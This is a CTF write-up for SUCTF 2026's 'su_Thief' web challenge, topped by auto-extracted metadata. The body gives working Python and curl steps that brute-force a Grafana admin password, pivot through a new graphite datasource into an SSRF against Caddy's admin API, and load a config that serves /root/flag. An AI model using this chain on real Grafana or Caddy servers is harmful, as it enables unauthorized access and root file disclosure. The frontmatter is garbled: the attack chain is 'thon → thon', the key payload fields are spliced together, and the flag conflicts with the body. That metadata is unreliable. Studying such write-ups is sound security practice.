---
title: "su_Thief"
contest: "suctf-2026-writeups"
year: "2026"
difficulty: "medium"
vuln_type: "web_ssrf"
tags:
  - "Web"
  - "Difficulty"
  - "Medium"
  - "Flag"
  - "SUCTF"
  - "c4ddy_4dm1n_4p1_2019_pr1v35c"
attack_chain: "thon → thon"
key_payload: "python3 solve.py http://156.239.26.40:13333 / curl -sI` reveals Caddy Server with redirect to `/login` / CTF{c4ddy_4dm1n_4p1_2019_pr1v35c}"
one_liner: "su_Thief"
lesson: "- **Caddy admin API on localhost:2019** is a powerful attack surface if accessible via SSRF. It allows full reconfiguration of the web server, including adding file_server routes.
- **Grafana datasource proxy restrictions** vary by datasource type. Prometheus blocks POST, but graphite/graphite don't. Creating a new datasource of a permissive type bypasses these restrictions.
- **Caddy's `/load` endpoint** replaces the entire config atomically. By placing a file_server route before the reverse_pr"
quality: "medium"
full_path: "suctf-2026-writeups-su_Thief.full.md"
meta_path: "suctf-2026-writeups-su_Thief.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "su_Thief"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 5
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hax1ng/suctf-2026-writeups/blob/main/web/su_Thief.md"
wp_author: "hax1ng"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（suctf-2026-writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: suctf-2026-writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# su_Thief

# su_Thief

**Category:** Web | **Difficulty:** Medium | **Flag:** `SUCTF{c4ddy_4dm1n_4p1_2019_pr1v35c}`

## TL;DR
Grafana 11.0.0 with a weak admin password has a datasource pointing to the Caddy admin API (localhost:2019). Brute force the password, SSRF through the datasource proxy to Caddy's admin API, inject a file_server route, and read `/root/flag`.

## What We're Given
A Grafana instance behind a Caddy reverse proxy, accessible on 4 ports (13333-13336). The challenge description says: *"The lazy admin neglected that the closest thief around him could help him steal /root/flag"*.

- **"lazy admin"** = weak admin password (`1q2w3e`, a keyboard walk pattern)
- **"closest thief"** = the Caddy admin API on localhost:2019, reachable via a pre-configured datasource
- **"steal /root/flag"** = modify Caddy's config to serve the flag file

## Initial Recon
- `curl -sI` reveals Caddy Server with redirect to `/login`
- `/api/health` confirms Grafana v11.0.0
- Boot data shows `sql_expressions: true` (CVE-2024-9264 surface), `publicDashboardsEnabled: true`
- Signup is disabled, auth proxy is disabled, no OAuth
- Standard default credentials (`admin:admin`) don't work — password has been changed

## The Vulnerability / Trick

This is a **three-step chain**:

### Step 1: Weak Password
The "lazy admin" used `1q2w3e` — a classic keyboard walk pattern found in the rockyou wordlist. Brute forcing the top ~1200 passwords from rockyou finds it. Grafana's login API doesn't rate limit by default.

### Step 2: SSRF to Caddy Admin API
Once logged in, we discover a datasource called `caddy-ssrf` pointing to `http://localhost:2019` — the Caddy admin API. This API lets you read and modify Caddy's entire server configuration.

The catch: the datasource is type `prometheus`, and Grafana blocks non-allowlisted POST requests for Prometheus datasources. The bypass is to create a **new datasource** of type `graphite` (which doesn't have POST restrictions) pointing to the same `localhost:2019`.

### Step 3: Caddy Config Injection
With POST access to the Caddy admin API, we use the `/load` endpoint to replace the entire server configuration. We inject a `file_server` route that serves `/root/flag` at a custom path `/get-flag`, placed before the default `reverse_proxy` catch-all.

Key insight: Caddy runs as root (it binds port 80), so its `file_server` can read `/root/flag` even though the Grafana process (grafana user) cannot.

## Building the Exploit

### 1. Brute force the password
```python
# Use rockyou top passwords with concurrent requests
passwords = open('/usr/share/wordlists/rockyou.txt', errors='ignore').readlines()
for pw in passwords:
    r = requests.post(f'{TARGET}/login', json={'user': 'admin', 'password': pw.strip()})
    if 'Logged in' in r.text:
        print(f'Found: {pw.strip()}')  # -> 1q2w3e
        break
```

### 2. Create a graphite datasource for SSRF
```python
s.post(f'{TARGET}/api/datasources', json={
    'name': 'caddy-exploit',
    'type': 'graphite',  # Allows POST through proxy
    'access': 'proxy',
    'url': 'http://localhost:2019',
})
```

### 3. Inject Caddy config via /load
```python
s.post(f'{TARGET}/api/datasources/proxy/uid/{ds_uid}/load', json={
    'apps': {'http': {'servers': {'srv0': {
        'listen': [':80'],
        'routes': [
            {
                'match': [{'path': ['/get-flag']}],
                'handle': [
                    {'handler': 'rewrite', 'uri': '/flag'},
                    {'handler': 'file_server', 'root': '/root/'}
                ]
            },
            {
                'handle': [{'handler': 'reverse_proxy',
                           'upstreams': [{'dial': '127.0.0.1:3000'}]}]
            }
        ]
    }}}}
})
```

### 4. Read the flag
```bash
curl http://156.239.26.40:13333/get-flag
# SUCTF{c4ddy_4dm1n_4p1_2019_pr1v35c}
```

## Running It
```
$ python3 solve.py http://156.239.26.40:13333
[*] Logging in to Grafana...
[+] Logged in as admin
[*] Checking datasources...
[+] Found 1 datasource(s)
    - caddy-ssrf (prometheus) -> http://localhost:2019
[*] Creating graphite datasource for Caddy admin API SSRF...
[+] Datasource created: cffyjlf8p9p1cf
[*] Reading Caddy config via SSRF...
[+] Caddy config: {"apps": {"http": {"servers": ...
[*] Injecting file_server route to serve /root/flag...
[+] Caddy config loaded successfully
[*] Reading flag...
[+] FLAG: SUCTF{c4ddy_4dm1n_4p1_2019_pr1v35c}
```

## Key Takeaways
- **Caddy admin API on localhost:2019** is a powerful attack surface if accessible via SSRF. It allows full reconfiguration of the web server, including adding file_server routes.
- **Grafana datasource proxy restrictions** vary by datasource type. Prometheus blocks POST, but graphite/graphite don't. Creating a new datasource of a permissive type bypasses these restrictions.
- **Caddy's `/load` endpoint** replaces the entire config atomically. By placing a file_server route before the reverse_proxy catch-all, new routes take precedence.
- **Privilege difference matters**: Caddy runs as root (port 80), Grafana runs as grafana user. SSRF from Grafana to Caddy effectively escalates from grafana-user file access to root file access.
- **The flag says it all**: `c4ddy_4dm1n_4p1_2019_pr1v35c` = "Caddy admin API 2019 privesc"
